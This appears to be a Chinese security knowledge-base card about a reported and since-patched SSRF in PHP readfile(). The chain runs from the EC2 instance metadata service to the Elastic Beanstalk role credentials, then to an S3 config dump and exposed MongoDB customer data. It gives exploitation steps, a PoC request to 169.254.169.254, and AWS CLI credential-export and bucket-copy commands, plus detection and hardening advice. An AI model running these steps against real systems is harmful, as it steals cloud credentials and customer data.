---
id: cloud-metadata-ssrf-readfile-elasticbeanstalk-role-s3-config-mongodb
title: PHP readfile(path) 的 URL wrapper SSRF → /etc/motd 认出 Elastic Beanstalk → EC2 IMDSv1 取 aws-elasticbeanstalk-ec2-role 临时凭证 → aws s3 cp 桶内 database.js/payment.config 泄露 MongoDB 凭据
type: scenario
domain: cloud
path: cloud/metadata
technique: readfile-url-wrapper-ssrf-elasticbeanstalk-imds-s3-config-mongodb
tags:
- ssrf
- php
- readfile
- aws
- imds
- imdsv1
- elasticbeanstalk
- s3
- metadata
- credential
- mongodb
- chain
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1353
  verified_at: '2026-12-17T10:00:04+08:00'
  notes: '已对照原文全文与img/07-16逐图核对：path=http://google.com 回显SSRF、file:///etc/passwd、file:///etc/motd 的 Elastic Beanstalk 横幅、user-data（cloud-config.txt repo_upgrade: none/repo_releasever: 2018.03、user-data.txt bash）、local-hostname（ap-southeast-1.compute.internal）、instance-identity/document（accountId、region ap-southeast-1、availabilityZone ap-southeast-1a、instanceType m4.large、architecture x86_64）、iam/security-credentials/aws-elasticbeanstalk-ec2-role 的 AccessKeyId/SecretAccessKey/Token、aws-cli export 与 aws s3 cp --recursive、database.js（process.env.MONGOLAB_URI || process.env.MONGOHQ_URL || ''mongodb://...''）与 productdetails 集合 10K+ 记录均与原文/截图一致；未设affected_versions正确（原文未给版本区间）；无CVE。dedup 重跑仅命中自身+3 related（与 cloud-metadata-ssrf-imdsv1-iam-credential 为 new/非同链），其余new；路径 cloud/metadata 合法、domain==path 首段；正文无 sources/source_url/作者名/文章ID/比赛名（http://169.254.169.254 等为利用载荷本身）；wikilink 均存在。'
url: /docs/cloud/metadata/cloud-metadata-ssrf-readfile-elasticbeanstalk-role-s3-config-mongodb/
draft: false
kb_aliases:
- readfile SSRF
- PHP readfile path 参数 SSRF
- download_handler.php SSRF
- Elastic Beanstalk IMDS 凭证
- aws-elasticbeanstalk-ec2-role
- elasticbeanstalk S3 桶 配置文件 凭据
- instance-identity/document accountId region
- user-data cloud-config
---

## 一句话结论

`download_handler.php?path=` 的 `readfile($_GET['path'])` 在 `allow_url_fopen` 下接受 URL：`path=http://google.com` 会由服务端抓取并回显（回显型 SSRF），`path=file:///etc/passwd` 同理可读本地文件。用 `file:///etc/motd` 读到 Elastic Beanstalk 横幅后，经 SSRF 依次读 `http://169.254.169.254/latest/user-data`、`/latest/meta-data/local-hostname/`、`/latest/dynamic/instance-identity/document`（拿到 accountId、region=ap-southeast-1 等）、`/latest/meta-data/iam/security-credentials/aws-elasticbeanstalk-ec2-role` 取临时凭证（AccessKeyId/SecretAccessKey/Token）；配好 aws-cli 后 `aws s3 cp s3://elasticbeanstalk-ap-southeast-1-<account-id>/ ... --recursive` 拉下应用源桶，从 `database.js`/`config.js`/`app.js`/`payment.config` 拿到明文 MongoDB URI 等凭据，连上数据库读到 10K+ 客户数据。

## 原理

- **PHP `readfile()` 即 SSRF**：`allow_url_fopen=On` 时 `readfile()` 接受 URL 包装器——`http://` 发起服务端 HTTP 请求并把响应体输出（回显），`file://` 读本地文件（原文也试过 `dict://`、`ftp://`、`gopher://`，能用的包括 `file://`）。于是同一个 `path` 参数：本地路径给 LFI（见关联卡），URL 给回显型 SSRF。
- **线索发现**：`path=file:///etc/motd` 返回 Elastic Beanstalk 的登录横幅（`*** Elastic Beanstalk *** Amazon Linux AMI — This EC2 instance is managed by AWS Elastic Beanstalk. Changes made via SSH WILL BE LOST if the instance is replaced by auto-scaling...`）→ 判定实例由 AWS Elastic Beanstalk 部署。
- **IMDSv1 枚举**（`169.254.169.254`，无需 token）：
  - `/latest/user-data` → `multipart/mixed`：`cloud-config.txt`（`repo_upgrade: none`、`repo_releasever: 2018.03`、`cloud_final_modules: - [scripts-user, always]`）与 `user-data.txt`（bash：`exec > >(tee -a /var/log/eb-cfn-init.log|logger -t [eb-cfn-init] -s 2>/dev/console)` 等）；
  - `/latest/meta-data/local-hostname/` → `ip-…ap-southeast-1.compute.internal`；
  - `/latest/dynamic/instance-identity/document` → JSON：`accountId`（6440…）、`region`（ap-southeast-1）、`availabilityZone`（ap-southeast-1a）、`instanceType`（m4.large）、`architecture`（x86_64）、`imageId`、`instanceId`、`privateIp` 等；
  - `/latest/meta-data/iam/security-credentials/aws-elasticbeanstalk-ec2-role` → `{"Code":"Success","Type":"AWS-HMAC","AccessKeyId":"ASIAZ…","SecretAccessKey":"…","Token":"…","Expiration":…}`。
- **凭证到 S3**：Elastic Beanstalk 的实例角色默认是 `aws-elasticbeanstalk-ec2-role`；EB 应用源桶按 `elasticbeanstalk-<region>-<account-id>` 命名，所以 `instance-identity/document` 的 region + accountId 正好能拼出桶名。把 `AWS_ACCESS_KEY_ID`/`AWS_SECRET_ACCESS_KEY`/`AWS_SESSION_TOKEN`/`AWS_DEFAULT_REGION` 导出后，`aws s3 ls` 再 `aws s3 cp s3://elasticbeanstalk-ap-southeast-1-<account-id>/ ./Downloads --recursive` 即可全量下载。
- **S3 → 数据库**：桶内有 `database.js`（`mongoose` 连接串 `process.env.MONGOLAB_URI || process.env.MONGOHQ_URL || 'mongodb://…'`）、`config.js`、`app.js`、`payment.config`——含支付哈希密钥与盐、数据库凭据、内部工具账号口令、明文 MongoDB 凭据；用其连上 MongoDB 即读到 `productdetails` 集合（`phoneNumber`、`lastSentDate`、`count` 等字段）的 10K+ 客户记录。

## 触发条件

- 存在把用户输入交给 PHP 文件函数/流包装器的入口（本例 `download_handler.php?path=` 的 `readfile()`），且 `allow_url_fopen=On`、响应会回显文件内容。
- 目标在 EC2 且 IMDSv1 可用（未强制 IMDSv2 token；若 SSRF 只发 GET 无法带 `X-aws-ec2-metadata-token` 头则只能打 IMDSv1）。
- 实例绑定了 IAM 角色（EB 环境默认 `aws-elasticbeanstalk-ec2-role`，且对源桶有读权限）。
- 应用源桶里放有明文数据库/支付配置（`database.js`/`payment.config` 等）。

## 利用步骤

1. 确认 SSRF 回显：`path=http://google.com` 返回 Google 首页；`path=file:///etc/passwd` 读本地文件。
2. `path=file:///etc/motd` → 看到 Elastic Beanstalk 横幅。
3. `path=http://169.254.169.254/latest/user-data`（user-data / cloud-config）、`.../latest/meta-data/local-hostname/`、`.../latest/dynamic/instance-identity/document`（取 accountId、region）。
4. `path=http://169.254.169.254/latest/meta-data/iam/security-credentials/aws-elasticbeanstalk-ec2-role` → 取 AccessKeyId / SecretAccessKey / Token。
5. 本地配置：`export AWS_DEFAULT_REGION=ap-southeast-1 AWS_ACCESS_KEY_ID=ASIAZ… AWS_SECRET_ACCESS_KEY=… AWS_SESSION_TOKEN=…`；`aws s3 ls`；`aws s3 cp s3://elasticbeanstalk-ap-southeast-1-<account-id>/ ./Downloads --recursive`。
6. 翻桶内 `database.js`（MongoDB URI）、`payment.config`（支付 hash key/salt）等配置，连上 MongoDB 读客户数据；原文报告后厂商修补并轮换了全部受影响凭据与密钥。

## PoC

```http
GET /downloadcallback/download_handler.php?path=http://169.254.169.254/latest/meta-data/iam/security-credentials/aws-elasticbeanstalk-ec2-role HTTP/1.1
Host: <target>
```

```json
{"Code":"Success","LastUpdated":"...","Type":"AWS-HMAC","AccessKeyId":"ASIAZ...","SecretAccessKey":"...","Token":"...","Expiration":"..."}
```

```bash
export AWS_DEFAULT_REGION=ap-southeast-1
export AWS_ACCESS_KEY_ID=ASIAZ...
export AWS_SECRET_ACCESS_KEY=...
export AWS_SESSION_TOKEN=...
aws s3 cp s3://elasticbeanstalk-ap-southeast-1-<account-id>/ ./Downloads --recursive
```

桶内 `database.js` 片段（原文截图）：

```js
...tionString = process.env.MONGOLAB_URI || process.env.MONGOHQ_URL || 'mongodb://...';
```

## 变体与关联

- 同一 handler 的 LFI 用法：[[web-generic-file-inclusion-download-handler-path-readfile-traversal]]。
- 通用 IMDSv1 SSRF 手法：[[cloud-metadata-ssrf-imdsv1-iam-credential]]；IMDSv2 变体：[[cloud-metadata-ssrf-imdsv2-token-credential]]。
- 以 Web 入口打云元数据的同类卡：[[cloud-metadata-ueditor-catchimage-aliyun-ram-credential]]、[[web-generic-ssrf-origin-ip-direct-waf-bypass-cache-query-miss-imds-identity-credentials]]。
- Elastic Beanstalk 角色默认 S3 写权限（上传 webshell）：[[cloud-cloud-iam-elasticbeanstalk-role-s3-bucket-webshell-rce]]。
- 下载接口 LFI 读 ~/.aws/credentials 的另一条路：[[web-generic-file-inclusion-download-traversal-aws-credentials]]。
- 模式：云上「SSRF→IMDS→实例角色→S3→配置/源码里的数据库凭据→数据库」是一条常见完整链；Elastic Beanstalk 的桶名可从 `instance-identity/document` 的 region+accountId 推出。

## 检测与防御

- **入口修复**：`readfile` 的 `path` 做白名单/`realpath` 前缀校验、拒绝 `://`（或关闭 `allow_url_fopen`）；对下载 handler 做统一文件下载鉴权。
- **云侧**：EC2 强制 IMDSv2 且 `HttpPutResponseHopLimit=1`；不给实例角色过宽权限；EB 源桶禁止放明文凭据（`database.js`/`payment.config` 用环境变量/Secrets Manager/KMS），或收紧角色对源桶的读权限；泄露后轮换全部凭据。
- **检测**：Web 访问日志中 `path=` 含 `http://`、`169.254.169.254`、`security-credentials`、`/etc/`；CloudTrail 中来自实例外 IP 的使用实例角色 `s3:GetObject` / `s3:ListBucket`（GuardDuty `UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration`）。
